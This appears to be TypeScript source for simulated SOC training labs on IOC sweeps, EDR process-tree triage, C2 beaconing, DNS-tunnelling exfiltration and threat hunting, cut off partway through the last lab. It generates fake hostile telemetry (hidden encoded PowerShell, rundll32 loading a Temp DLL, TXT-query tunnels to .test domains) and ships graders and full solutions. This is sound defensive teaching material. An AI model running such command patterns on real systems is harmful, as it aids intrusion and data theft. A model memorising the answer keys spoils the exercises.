// SOC-011 … SOC-020: IOCs, EDR alerts, beaconing, exfiltration, threat hunting, timelines, MITRE ATT&CK
// mapping, containment, incident reporting and the full SOC investigation challenge.
// All events, intel, processes and alerts are simulated training data.
import { createRng, type Rng } from '../../engine/rng';
import type { Topology } from '../../engine/types';
import { labById } from '../catalog';
import type { FunctionalLab, Task } from '../types';
import { hard, pickAnswer } from './common';
import { answerEq, failR, fileAt, pass, sh, sysIn, dirAt } from './linuxCommon';
import { addUser, userByName } from '../../os/linux/sys';
import { syncAccountFiles } from '../../os/linux/cmdSystem';
import { refang } from '../../os/linux/soccmds';
import { actions, alertState, BAD_DOMAINS, DAY, dnsNoise, fileText, fwNoise, H, isolated, iso, kv, logonNoise, M, proxyNoise, reach, savedEvents, savedTop, socEnv, sq, type Soc } from './socCommon';

const ANALYST = 'SOC-WS';
const extIp = (rng: Rng, pre: string[]) => `${rng.pick(pre)}.${rng.int(100, 250)}`;
const b64 = (rng: Rng, n: number) => Array.from({ length: n }, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'[rng.int(0, 61)]).join('');
const hex = (rng: Rng, n: number) => Array.from({ length: n }, () => '0123456789abcdef'[rng.int(0, 15)]).join('');
const b32 = (rng: Rng, n: number) => Array.from({ length: n }, () => 'abcdefghijklmnopqrstuvwxyz234567'[rng.int(0, 31)]).join('');

/** Endpoint compromise chain in the EDR index: Office → cmd → PowerShell (encoded) → rundll32 beacon. */
function edrChain(soc: Soc, host: string, user: string, t0: number, c2dom: string) {
  const { rng } = soc;
  const p = rng.int(3000, 6000);
  const enc = b64(rng, 60);
  const dll = `C:\\Users\\${user}\\AppData\\Local\\Temp\\${rng.pick(['upd', 'msvc', 'cache'])}${rng.int(10, 99)}.dll`;
  const sha = hex(rng, 64);
  const e = [
    soc.add('edr', t0, { host, pid: p, ppid: 1200, image: 'winword.exe', cmdline: `"C:\\Program Files\\Microsoft Office\\WINWORD.EXE" /n "C:\\Users\\${user}\\Downloads\\Invoice_${rng.int(1000, 9999)}.docm"`, user, sha256: hex(rng, 64) }),
    soc.add('edr', t0 + 9000, { host, pid: p + 12, ppid: p, image: 'cmd.exe', cmdline: 'cmd.exe /c powershell -nop -w hidden -enc ' + enc.slice(0, 20) + '…', user, sha256: hex(rng, 64) }),
    soc.add('edr', t0 + 9800, { host, pid: p + 20, ppid: p + 12, image: 'powershell.exe', cmdline: `powershell -nop -w hidden -enc ${enc}`, user, sha256: hex(rng, 64), alert: 'Office application spawned encoded PowerShell', severity: 'high', technique: 'T1059.001' }),
    soc.add('edr', t0 + 21000, { host, pid: p + 33, ppid: p + 20, image: 'rundll32.exe', cmdline: `rundll32.exe ${dll},Start`, user, sha256: sha, dest_domain: c2dom, alert: 'rundll32 network connection to rare domain', severity: 'high', technique: 'T1218.011' }),
  ];
  return { pids: { word: p, cmd: p + 12, ps: p + 20, rundll: p + 33 }, sha, dll, events: e };
}

// ------------------------------------------------------------------ SOC-011
export const SOC011: FunctionalLab = {
  meta: labById('SOC-011')!,
  canonicalSeed: 711011,
  concept: `Indicators of compromise (IOCs) are observable artefacts of an attack:
  atomic – IP addresses, domains, URLs, e-mail addresses, file hashes (MD5/SHA-1/SHA-256), file names, registry keys
  (the "pyramid of pain": hashes and IPs are trivial for attackers to change; TTPs are hardest)
Reports share IOCs DEFANGED (evil[.]test, hxxps://, 10.0.0[.]1). Workflow:
  1. Extract and classify every IOC; refang for searching (refang < report).
  2. Sweep all data sources: dns query, proxy domain/url, fw dest, edr sha256/image.
  3. Record hits: which hosts, when – each hit is a lead, not yet a verdict.
  siem search 'index=* (query IN (a.test,b.test) OR domain IN (a.test,b.test) OR dest IN (1.2.3.4) OR sha256=…)'`,
  takeaways: ['Classify IOCs by type before sweeping.', 'Search every relevant field in every index.', 'Hashes and IPs change easily – behaviours last longer.'],
  related: ['SOC-009', 'SOC-012', 'SOC-015'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03', 'WKS-04'] });
    const hosts = [0, 1, 2, 3].map((i) => soc.ip(`e${i}`));
    const start = DAY + 4 * H;
    proxyNoise(soc, hosts.map((ip, i) => ({ ip, user: soc.users[i] })), start, 14 * H, 150);
    dnsNoise(soc, hosts, start, 14 * H, 150);
    fwNoise(soc, hosts, start, 14 * H, 120);
    const [d1, d2] = rng.shuffle(BAD_DOMAINS).slice(0, 2);
    const ip1 = extIp(rng, ['91.215.85', '194.165.16']);
    const ip2 = extIp(rng, ['5.188.206', '45.142.212']);
    const sha = hex(rng, 64);
    const fname = rng.pick(['svchost32.exe', 'OneDriveUpdate.exe', 'chrome_patch.exe']);
    const url = `https://${d2}/static/${rng.pick(['a', 'b', 'c'])}${rng.int(10, 99)}.bin`;
    const [hDns, hEdr, hFw] = rng.shuffle([0, 1, 2, 3]).slice(0, 3);
    const want: number[] = [];
    want.push(Number(soc.add('dns', start + rng.int(1, 5) * H, { host: 'DNS01', src: hosts[hDns], query: d1, qtype: 'A', rcode: 'NOERROR', answer: ip1 }).eid));
    want.push(Number(soc.add('proxy', start + rng.int(6, 8) * H, { host: 'PROXY', src: hosts[hDns], user: soc.users[hDns], domain: d2, url, method: 'GET', status: 200, bytes_out: 400, bytes_in: 204800, category: 'uncategorized' }).eid));
    want.push(Number(soc.add('edr', start + rng.int(8, 10) * H, { host: `WKS-0${hEdr + 1}`, pid: rng.int(2000, 9000), ppid: 812, image: fname, cmdline: `C:\\Users\\Public\\${fname}`, user: soc.users[hEdr], sha256: sha }).eid));
    want.push(Number(soc.add('fw', start + rng.int(10, 12) * H, { host: 'EDGE-FW', action: 'allow', src: hosts[hFw], src_port: 50123, dest: ip2, dest_port: 443, proto: 'tcp', bytes_out: 5100, bytes_in: 2200, rule: 'LAN-OUT' }).eid));
    const s = soc.ws.sys!;
    dirAt(s, '/home/student/intel', 0o755, 'student', 'student');
    const D = (x: string) => x.replace(/\.(\w+)$/, '[.]$1');
    const DI = (x: string) => x.replace(/\.(\d+)$/, '[.]$1');
    fileAt(s, '/home/student/intel/report.txt', `THREAT REPORT – campaign "${rng.pick(['GLASS LYNX', 'COPPER HERON', 'SILENT OTTER'])}" (TLP:AMBER, training data)\n\nThe actor delivers a loader named ${fname} (SHA-256 ${sha}) which beacons to ${D(d1)} and downloads stage two from hxxps://${D(d2)}${url.slice(8 + d2.length)}.\nInfrastructure observed: ${DI(ip1)} (resolves from ${D(d1)}) and ${DI(ip2)} (fallback C2, TCP 443).\nRecommended: block all indicators and sweep 30 days of logs.\n`, 0o644, 'student', 'student');
    soc.finalize({ intel: [[d1, 'domain', 'malicious', 'vendor-feed', 'C2'], [d2, 'domain', 'malicious', 'vendor-feed', 'payload'], [ip1, 'ip', 'malicious', 'vendor-feed', 'C2'], [ip2, 'ip', 'malicious', 'vendor-feed', 'C2'], [sha, 'sha256', 'malicious', 'vendor-feed', 'loader']] });
    const iocs: [string, string][] = [['domain', d1], ['domain', d2], ['ip', ip1], ['ip', ip2], ['sha256', sha], ['url', url], ['filename', fname]];
    const tasks: Task[] = [
      { id: 'csv', text: 'Write ~/cases/iocs.csv with lines type,value for EVERY IOC in the report (types: ip, domain, url, sha256, filename), values refanged.', explain: 'refang < report; classify each.', check: ({ topo }) => {
          const rows = fileText(topo, 'ws', '/home/student/cases/iocs.csv').split('\n').map((l) => l.split(',').map((x) => x.trim()));
          for (const [ty, v] of iocs) if (!rows.some((r) => r[0]?.toLowerCase() === ty && r[1]?.toLowerCase() === v.toLowerCase())) return failR(`Missing or misclassified IOC: ${ty} ${v.slice(0, 24)}…`);
          return pass('All IOCs extracted and classified.');
        } },
      { id: 'sweep', text: 'Save a search named ioc-sweep returning exactly the events (any index) that match the report\'s IOCs.', explain: 'Search the right field in each index.', check: ({ topo }) => savedEvents(topo, 'ioc-sweep', want) },
      { id: 'q1', text: `Answer: the internal IP that resolved ${d1}.`, explain: 'index=dns', check: ({ answers }) => answerEq(answers, 'q1', hosts[hDns], 'IP') },
      { id: 'q2', text: 'Answer: the host where the loader hash was seen.', explain: 'index=edr sha256=…', check: ({ answers }) => answerEq(answers, 'q2', `WKS-0${hEdr + 1}`, 'Host') },
      { id: 'q3', text: 'Answer: which IOC type is easiest for an attacker to change?', explain: 'Pyramid of pain.', check: ({ answers }) => pickAnswer(answers, 'q3', 'File hash') },
    ];
    const csv = ['type,value', ...iocs.map(([a, b]) => `${a},${b}`)];
    const q = `index=* (query IN (${d1},${d2}) OR domain IN (${d1},${d2}) OR dest IN (${ip1},${ip2}) OR sha256=${sha} OR image=${fname})`;
    const cmds = [`printf '%s\\n' ${csv.map(sq).join(' ')} > ~/cases/iocs.csv`, `siem save ioc-sweep ${sq(q)}`];
    return {
      seed,
      brief: `A partner shared a threat report (~/intel/report.txt) with defanged indicators. Extract and classify every IOC, then sweep the SIEM (dns, proxy, fw, edr) for any sighting in our environment and save that sweep.`,
      summary: `${d1} ${ip1}`,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: `Host that resolved the C2 domain` }, { id: 'q2', label: 'Host with the loader hash' }, { id: 'q3', label: 'Easiest IOC to change', options: ['File hash', 'Attacker TTPs', 'Tools', 'Network artefacts like URI patterns'] }],
      examMinutes: 30,
      guided: [
        { title: 'Read & refang', device: ANALYST, cmd: 'refang < ~/intel/report.txt', body: 'Domains, IPs, URL, hash, file name.' },
        { title: 'Intel feed', device: ANALYST, cmd: `ti lookup ${d1} ${ip1}`, body: 'Feed agrees: malicious.' },
        { title: 'Which fields?', device: ANALYST, cmd: 'siem fields dns ; siem fields proxy ; siem fields edr', body: 'query, domain, dest, sha256, image.' },
        { title: 'Sweep', device: ANALYST, cmd: `siem search ${sq(q)}`, body: 'Then save it as ioc-sweep.' },
      ],
      hints: ['Classify, refang, then search the right field per index.', 'refang turns [.] back into dots.', 'OR groups: (a OR b OR c)', 'field IN (x,y)', cmds.join('\n')],
      solution: `${csv.join('\n')}\n${cmds[1]}`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: hosts[hDns], q2: `WKS-0${hEdr + 1}`, q3: 'File hash' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-012
export const SOC012: FunctionalLab = {
  meta: labById('SOC-012')!,
  canonicalSeed: 712012,
  concept: `EDR alerts come with process telemetry. Read the PROCESS TREE, not just the alerting process:
  winword.exe → cmd.exe → powershell.exe -nop -w hidden -enc …  → rundll32.exe C:\\Users\\…\\Temp\\x.dll,Start
An Office app spawning a shell, encoded/hidden PowerShell, LOLBins (rundll32, regsvr32, mshta) loading from user-writable paths and making network connections = malicious execution chain.
The same "Suspicious PowerShell" rule can fire on legitimate admin tooling (SCCM ccmexec.exe → powershell -File C:\\Windows\\CCM\\…signed script) – check the parent, path, signer and change records.
Response options: isolate the host (network containment, keeps forensic state), kill the malicious process, quarantine the file – then investigate scope.
  edr alerts | edr tree HOST | edr isolate HOST | edr kill HOST PID`,
  takeaways: ['Judge an alert by its whole process tree.', 'Office → shell → encoded PowerShell → LOLBin = compromise.', 'Isolate and kill on the right host only.'],
  related: ['SOC-011', 'SOC-018', 'SOC-017'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const c2dom = rng.pick(BAD_DOMAINS);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03'], internet: [{ name: 'INET-C2', id: 'c2', services: [['https', 443]] }, { name: 'INET-WEB', id: 'web', services: [['https', 443]] }] });
    const [bad, good] = rng.shuffle([0, 1, 2]);
    const badHost = `WKS-0${bad + 1}`;
    const goodHost = `WKS-0${good + 1}`;
    const start = DAY + 9 * H;
    const ch = edrChain(soc, badHost, soc.users[bad], start + rng.int(1, 4) * H, c2dom);
    const pid = rng.int(7000, 9000);
    soc.add('edr', start + 30 * M, { host: goodHost, pid: pid, ppid: 700, image: 'ccmexec.exe', cmdline: 'C:\\Windows\\CCM\\CcmExec.exe', user: 'SYSTEM', sha256: hex(rng, 64), signer: 'Microsoft Corporation' });
    soc.add('edr', start + 31 * M, { host: goodHost, pid: pid + 8, ppid: pid, image: 'powershell.exe', cmdline: 'powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Windows\\CCM\\SystemTemp\\inventory.ps1', user: 'SYSTEM', sha256: hex(rng, 64), signer: 'Microsoft Corporation', alert: 'Suspicious PowerShell execution policy bypass', severity: 'medium', technique: 'T1059.001' });
    const [ab, ag] = rng.shuffle(['AL-6001', 'AL-6002']);
    soc.alert({ id: ab, time: ch.events[2]._time + 60_000, rule: 'EDR: Office spawned encoded PowerShell', severity: 'high', host: badHost, user: soc.users[bad], summary: 'winword.exe child process chain' });
    soc.alert({ id: ag, time: start + 32 * M, rule: 'EDR: PowerShell execution policy bypass', severity: 'medium', host: goodHost, user: 'SYSTEM', summary: 'powershell.exe -ExecutionPolicy Bypass' });
    fileAt(soc.ws.sys!, '/home/student/cases/CHG-SCCM.txt', 'Standing change: SCCM hardware/software inventory script runs daily via CcmExec (SYSTEM) on all workstations.\n', 0o644, 'student', 'student');
    soc.finalize();
    const ids = [ab, ag];
    void ids;
    const tasks: Task[] = [
      { id: 'triage', text: 'Disposition both alerts: escalate the malicious chain (true-positive), close the admin activity (benign).', explain: 'Compare process trees.', check: ({ topo }) => {
          const r = alertState(topo, ab, ['escalated'], ['true-positive']);
          return r.pass ? alertState(topo, ag, ['closed'], ['benign', 'false-positive']) : r;
        } },
      { id: 'iso', text: `Isolate the compromised endpoint with EDR (and only that one). It must no longer reach the C2 server.`, explain: 'edr isolate HOST', check: ({ topo }) => {
          if (!isolated(topo, `e${bad}`)) return failR(`${badHost} is not isolated.`);
          if ([0, 1, 2].some((i) => i !== bad && isolated(topo, `e${i}`))) return failR('A healthy endpoint was isolated – business disruption without cause.');
          return reach(topo, `e${bad}`, byIp(topo, 'c2'), 443) ? failR('The host still reaches the C2.') : pass(`${badHost} contained.`);
        } },
      { id: 'kill', text: 'Kill the process that is beaconing to the C2.', explain: 'edr kill HOST PID', check: ({ topo }) => (actions(topo).some((a) => a.action === 'kill' && a.target === badHost && a.detail.includes(`pid=${ch.pids.rundll}`)) ? pass('Beacon process terminated.') : failR('The beaconing process was not killed (edr kill HOST PID).')) },
      { id: 'q1', text: 'Answer: the application that started the malicious chain.', explain: 'Root of the tree.', check: ({ answers }) => answerEq(answers, 'q1', 'winword.exe', 'Process') },
      { id: 'q2', text: 'Answer: the LOLBin used to run the payload DLL.', explain: 'Signed Windows binary abused.', check: ({ answers }) => answerEq(answers, 'q2', 'rundll32.exe', 'Process') },
      ...(hard(mode) ? [{ id: 'q3', text: 'Answer: the C2 domain contacted.', explain: 'dest_domain.', check: ({ answers }: { answers: Record<string, string> }) => answerEq(answers, 'q3', c2dom, 'Domain') }] : []),
    ];
    const cmds = [`siem alert ${ab} --status escalated --disposition true-positive`, `siem alert ${ag} --status closed --disposition benign --note "SCCM inventory (CHG-SCCM)"`, `edr isolate ${badHost}`, `edr kill ${badHost} ${ch.pids.rundll}`];
    return {
      seed,
      brief: `Two EDR alerts arrived (${ab}, ${ag}), both involving PowerShell. Use the EDR console to read each host's process tree, decide which is malicious, then respond on that host: network-isolate it and kill the process talking to the C2. Do not disrupt healthy machines.`,
      summary: badHost,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Chain started by' }, { id: 'q2', label: 'LOLBin' }, ...(hard(mode) ? [{ id: 'q3', label: 'C2 domain' }] : [])],
      examMinutes: 30,
      guided: [
        { title: 'EDR alerts', device: ANALYST, cmd: 'edr alerts', body: 'Two hosts, two PowerShell detections.' },
        { title: 'Tree 1', device: ANALYST, cmd: `edr tree ${badHost}`, body: 'Office → cmd → hidden encoded PowerShell → rundll32 from Temp.' },
        { title: 'Tree 2', device: ANALYST, cmd: `edr tree ${goodHost} ; cat ~/cases/CHG-SCCM.txt`, body: 'Signed SCCM agent running a known script.' },
        { title: 'Respond', device: ANALYST, cmd: `edr isolate ${badHost}`, body: 'Then edr kill the rundll32 PID.' },
      ],
      hints: ['Parent/child relationships tell the story.', 'edr tree HOST', 'Which tree starts in Office and ends in a DLL from Temp?', 'edr isolate HOST ; edr kill HOST PID', cmds.join('\n')],
      solution: cmds.join('\n'),
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: 'winword.exe', q2: 'rundll32.exe', ...(hard(mode) ? { q3: c2dom } : {}) }, events: [] };
      },
    };
  },
};
const byIp = (t: Topology, id: string) => t.devices.find((d) => d.id === id)!.ifaces.find((i) => i.ip)!.ip!;

// ------------------------------------------------------------------ SOC-013
export const SOC013: FunctionalLab = {
  meta: labById('SOC-013')!,
  canonicalSeed: 713013,
  concept: `C2 beaconing: implants check in on a timer (sleep + jitter). Signs in proxy/firewall data:
• one internal host → one rare external domain/IP, dozens-hundreds of times a day
• near-constant interval (60 s ± a few %), near-constant small request/response sizes
• often outside business hours, uncategorised/newly registered domains, odd user agents
Hunting:
  siem search 'index=proxy | stats count dc(src) as hosts avg(bytes_out) by domain | where hosts=1 | sort -count'
  siem search 'index=proxy domain=X | sort _time | delta _time as gap | stats avg(gap) min(gap) max(gap)'
Correlate with EDR (which process?) and DNS. Contain by blocking the destination at the egress firewall/proxy and isolating the host.`,
  takeaways: ['Regular interval + small constant size + rare domain = beacon.', 'delta _time measures the interval.', 'Block the destination, then work the host.'],
  related: ['SOC-003', 'SOC-014', 'SOC-012'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03', 'WKS-04'], internet: [{ name: 'INET-C2', id: 'c2', services: [['https', 443]] }, { name: 'INET-WEB', id: 'web', services: [['https', 443]] }] });
    const hosts = [0, 1, 2, 3].map((i) => soc.ip(`e${i}`));
    const start = DAY + 1 * H;
    proxyNoise(soc, hosts.map((ip, i) => ({ ip, user: soc.users[i] })), start, 20 * H, 260);
    const v = rng.int(0, 3);
    const dom = rng.pick(BAD_DOMAINS);
    const c2 = byIp(soc.t, 'c2');
    const interval = rng.pick([30, 60, 90, 120, 300]);
    const want: number[] = [];
    let t = start + rng.int(1, 3) * H;
    const n = Math.min(160, Math.floor((14 * H) / (interval * 1000)));
    for (let i = 0; i < n; i++) {
      want.push(Number(soc.add('proxy', t, { host: 'PROXY', src: hosts[v], user: soc.users[v], domain: dom, dest: c2, url: `https://${dom}/api/v2/${rng.pick(['sync', 'status', 'poll'])}`, method: 'POST', status: 200, bytes_out: 512 + rng.int(0, 8), bytes_in: 128 + rng.int(0, 4), category: 'uncategorized', user_agent: 'Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1)' }).eid));
      t += interval * 1000 + rng.int(-2, 2) * 1000;
    }
    soc.finalize();
    const tasks: Task[] = [
      { id: 'saved', text: 'Save a search named beacon returning exactly the beacon\'s proxy requests.', explain: 'index=proxy domain=…', check: ({ topo }) => savedEvents(topo, 'beacon', want) },
      { id: 'block', text: `Block the C2 destination (${c2}) at EDGE-FW: no internal host can reach it on 443, while normal web (INET-WEB) still works.`, explain: 'iptables FORWARD -d … -j DROP', check: ({ topo }) => {
          if (reach(topo, `e${v}`, c2, 443) || reach(topo, `e${(v + 1) % 4}`, c2, 443)) return failR('An internal host still reaches the C2 on 443.');
          if (!reach(topo, `e${v}`, byIp(topo, 'web'), 443)) return failR('Normal web access to INET-WEB is broken – block only the C2.');
          return pass('C2 blocked at the edge.');
        } },
      { id: 'q1', text: 'Answer: the beaconing host IP.', explain: 'Single src.', check: ({ answers }) => answerEq(answers, 'q1', hosts[v], 'IP') },
      { id: 'q2', text: 'Answer: the C2 domain.', explain: 'Rare domain.', check: ({ answers }) => answerEq(answers, 'q2', dom, 'Domain') },
      { id: 'q3', text: 'Answer: the beacon interval in seconds.', explain: 'avg(gap).', check: ({ answers }) => (Math.abs(Number(answers.q3) - interval) <= 2 ? pass('Interval correct.') : failR('Interval: measure the gap between requests (delta _time).')) },
      ...(hard(mode) ? [{ id: 'q4', text: 'Answer: what is odd about the user agent?', explain: 'Ancient IE string.', check: ({ answers }: { answers: Record<string, string> }) => pickAnswer(answers, 'q4', 'It claims an obsolete browser (IE 7) – typical of hard-coded malware') }] : []),
    ];
    const cmds = [`siem save beacon 'index=proxy domain=${dom}'`];
    const fwCmds = [`sudo iptables -I FORWARD -d ${c2} -j DROP`];
    return {
      seed,
      brief: `Threat intel suspects C2 activity but has no indicators. Hunt for beaconing in the proxy index: find the host, the destination and the timing. Save the search, then block the C2 address at EDGE-FW without breaking normal browsing.`,
      summary: `${hosts[v]} → ${dom} /${interval}s`,
      topology: soc.t,
      consoleDevices: ['ws', 'fw'],
      tasks,
      answers: [{ id: 'q1', label: 'Beaconing host IP' }, { id: 'q2', label: 'C2 domain' }, { id: 'q3', label: 'Interval (s)' }, ...(hard(mode) ? [{ id: 'q4', label: 'User agent', options: ['It claims an obsolete browser (IE 7) – typical of hard-coded malware', 'It is empty', 'It is a mobile browser', 'Nothing unusual'] }] : [])],
      examMinutes: 30,
      guided: [
        { title: 'Rare domains', device: ANALYST, cmd: "siem search 'index=proxy | stats count dc(src) as hosts avg(bytes_out) by domain | sort -count'", body: 'One domain, one host, many requests, constant size.' },
        { title: 'Timing', device: ANALYST, cmd: `siem search 'index=proxy domain=${dom} | sort _time | delta _time as gap | stats avg(gap) min(gap) max(gap)'`, body: 'Interval ± jitter.' },
        { title: 'Save', device: ANALYST, cmd: cmds[0], body: 'For the case and future detection.' },
        { title: 'Block', device: 'EDGE-FW', cmd: fwCmds[0], body: 'Destination-only rule.' },
      ],
      hints: ['Count + distinct hosts + size per domain.', 'Constant bytes_out is a tell.', 'sort _time | delta _time as gap', 'iptables -I FORWARD -d C2 -j DROP', `SOC-WS: ${cmds[0]}\nEDGE-FW: ${fwCmds[0]}`],
      solution: `SOC-WS: ${cmds[0]}\nEDGE-FW: ${fwCmds[0]}\nHost ${hosts[v]}, ${dom}, every ${interval}s`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        t = sh(t, 'fw', fwCmds);
        return { topo: t, answers: { q1: hosts[v], q2: dom, q3: String(interval), ...(hard(mode) ? { q4: 'It claims an obsolete browser (IE 7) – typical of hard-coded malware' } : {}) }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-014
export const SOC014: FunctionalLab = {
  meta: labById('SOC-014')!,
  canonicalSeed: 714014,
  concept: `Exfiltration indicators:
• VOLUME: unusual bytes_out from a host (especially servers) to a new external destination, often off-hours – stats sum(bytes_out) by src dest.
• DNS TUNNELLING: data encoded into subdomains – very long query names, high-entropy labels, many unique subdomains of ONE parent domain, TXT/NULL queries, high query volume from one host.
    siem search 'index=dns | eval qlen=len(query) | where qlen>50 | stats count by src'
• Cloud storage uploads, archive files (.7z/.rar) created before transfer.
Scope: which host, which data path, how much (MB), when, where to – then block the destination and preserve evidence.`,
  takeaways: ['Long, unique, high-entropy subdomains to one domain = DNS tunnelling.', 'Sum bytes_out per host/destination to size the loss.', 'Scope: who, what, how much, where, when.'],
  related: ['SOC-013', 'SOC-015', 'SOC-019'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03'], servers: [{ name: 'FILE01', id: 'file' }], internet: [{ name: 'INET-STORE', id: 'store', services: [['https', 443]] }, { name: 'INET-WEB', id: 'web', services: [['https', 443]] }] });
    const hosts = [0, 1, 2].map((i) => soc.ip(`e${i}`));
    const start = DAY;
    dnsNoise(soc, [...hosts, soc.ip('file')], start, 20 * H, 220);
    fwNoise(soc, hosts, start, 20 * H, 160);
    const th = rng.int(0, 2);
    const tdom = rng.pick(['t.cdn-telemetry-sync.test', 'n.api-metrics-node.test', 'x.update-checker-cdn.test']);
    const nq = rng.int(150, 260);
    for (let i = 0; i < nq; i++) soc.add('dns', start + 2 * H + i * rng.int(8, 15) * 1000, { host: 'DNS01', src: hosts[th], query: `${b32(rng, rng.int(48, 60))}.${i}.${tdom}`, qtype: 'TXT', rcode: 'NOERROR', answer: '"ok"' });
    const store = byIp(soc.t, 'store');
    const fileIp = soc.ip('file');
    const chunks = rng.int(3, 6);
    let total = 0;
    for (let i = 0; i < chunks; i++) {
      const b = rng.int(300, 900) * 1_000_000;
      total += b;
      soc.add('fw', start + 3 * H + i * 11 * M, { host: 'EDGE-FW', action: 'allow', src: fileIp, src_port: rng.int(49152, 65000), dest: store, dest_port: 443, proto: 'tcp', bytes_out: b, bytes_in: rng.int(20000, 90000), rule: 'LAN-OUT' });
    }
    const mb = Math.round(total / 1e6);
    const parent = tdom.split('.').slice(1).join('.');
    soc.finalize();
    const tasks: Task[] = [
      { id: 'saved', text: 'Save a search named dns-tunnel that ranks hosts by the number of DNS queries longer than 50 characters (most first).', explain: 'eval qlen=len(query) | where qlen>50 | stats count by src', check: ({ topo }) => savedTop(topo, 'dns-tunnel', 'src', hosts[th], 'tunnelling host') },
      { id: 'scope', text: 'Write ~/cases/exfil-scope.txt with tunnel_host=, tunnel_domain= (registered parent domain, e.g. evil.test), exfil_host=, exfil_dest=, exfil_mb= (total MB, 1 MB = 1,000,000 bytes).', explain: 'key=value lines.', check: ({ topo }) => {
          const k = kv(fileText(topo, 'ws', '/home/student/cases/exfil-scope.txt'));
          const exp: Record<string, string> = { tunnel_host: hosts[th], tunnel_domain: parent, exfil_host: fileIp, exfil_dest: store };
          for (const [key, v] of Object.entries(exp)) if ((k[key] ?? '').toLowerCase() !== v && !(key.endsWith('host') && (k[key] ?? '').toUpperCase() === (key === 'exfil_host' ? 'FILE01' : `WKS-0${th + 1}`))) return failR(`${key} is "${k[key] ?? 'missing'}".`);
          if (Math.abs(Number(k.exfil_mb) - mb) > 1) return failR(`exfil_mb is "${k.exfil_mb ?? 'missing'}" – sum bytes_out to the destination.`);
          return pass('Exfiltration scoped.');
        } },
      { id: 'block', text: 'Block the exfiltration destination at EDGE-FW (FILE01 can no longer reach it; normal web still works).', explain: 'iptables FORWARD', check: ({ topo }) => {
          if (reach(topo, 'file', store, 443)) return failR('FILE01 still reaches the exfil destination.');
          if (!reach(topo, 'e0', byIp(topo, 'web'), 443)) return failR('Normal web access is broken.');
          return pass('Destination blocked.');
        } },
      { id: 'q1', text: 'Answer: which DNS record type carried the tunnel?', explain: 'qtype.', check: ({ answers }) => answerEq(answers, 'q1', 'TXT', 'Type') },
    ];
    const lines = [`tunnel_host=${hosts[th]}`, `tunnel_domain=${parent}`, `exfil_host=${fileIp}`, `exfil_dest=${store}`, `exfil_mb=${mb}`];
    const cmds = ["siem save dns-tunnel 'index=dns | eval qlen=len(query) | where qlen>50 | stats count by src | sort -count'", `printf '%s\\n' ${lines.map(sq).join(' ')} > ~/cases/exfil-scope.txt`];
    const fwCmds = [`sudo iptables -I FORWARD -d ${store} -j DROP`];
    return {
      seed,
      brief: `Legal asks whether any data left the company last night. Examine the dns and fw indexes for two exfiltration channels: DNS tunnelling and bulk upload. Scope both (hosts, destination, volume), save the tunnelling detection, and block the upload destination at EDGE-FW.`,
      summary: `${hosts[th]} ${parent} / ${mb} MB`,
      topology: soc.t,
      consoleDevices: ['ws', 'fw'],
      tasks,
      answers: [{ id: 'q1', label: 'Tunnel record type' }],
      examMinutes: 35,
      guided: [
        { title: 'Long queries', device: ANALYST, cmd: "siem search 'index=dns | eval qlen=len(query) | where qlen>50 | stats count by src qtype | sort -count'", body: 'One host, TXT, hundreds of long names.' },
        { title: 'Which domain?', device: ANALYST, cmd: `siem search 'index=dns src=${hosts[th]} qtype=TXT | head 3 | table query'`, body: 'Random label + counter + parent domain.' },
        { title: 'Volume', device: ANALYST, cmd: "siem search 'index=fw action=allow | stats sum(bytes_out) as out by src dest | sort -out | head 5'", body: 'A server uploading gigabytes.' },
        { title: 'Block', device: 'EDGE-FW', cmd: fwCmds[0], body: 'Then write the scope file.' },
      ],
      hints: ['Two channels: DNS and bulk HTTPS.', 'eval qlen=len(query)', 'sum(bytes_out) by src dest', 'exfil_mb = sum / 1,000,000', `SOC-WS:\n${cmds.join('\n')}\nEDGE-FW: ${fwCmds[0]}`],
      solution: `SOC-WS:\n${cmds.join('\n')}\nEDGE-FW: ${fwCmds[0]}`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        t = sh(t, 'fw', fwCmds);
        return { topo: t, answers: { q1: 'TXT' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-015
export const SOC015: FunctionalLab = {
  meta: labById('SOC-015')!,
  canonicalSeed: 715015,
  concept: `Threat hunting is proactive: you assume compromise and look for evidence alerts missed.
1. Hypothesis – specific and testable: "An adversary established persistence with scheduled tasks that run scripts from user-writable paths."
2. Data – which sources show it (Windows 4698 task created / 4702 updated, Sysmon, EDR).
3. Query – baseline the normal (vendor updaters in Program Files) and look for the outliers (PowerShell, AppData, Users\\Public, encoded commands, odd names imitating Windows).
4. Findings – hosts, artefacts, times; confirmed or refuted. Turn good hunts into detections.
  siem search 'index=wineventlog EventCode=4698 | stats count dc(host) values(host) by task_name action'`,
  takeaways: ['Start with a testable hypothesis.', 'Baseline normal, then hunt outliers.', 'Document hypothesis, data, query and findings – even when nothing is found.'],
  related: ['SOC-011', 'SOC-017', 'SOC-012'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const names = ['WKS-01', 'WKS-02', 'WKS-03', 'WKS-04', 'WKS-05', 'WKS-06'];
    const soc = socEnv(rng, { endpoints: names });
    const start = DAY - 3 * 24 * H;
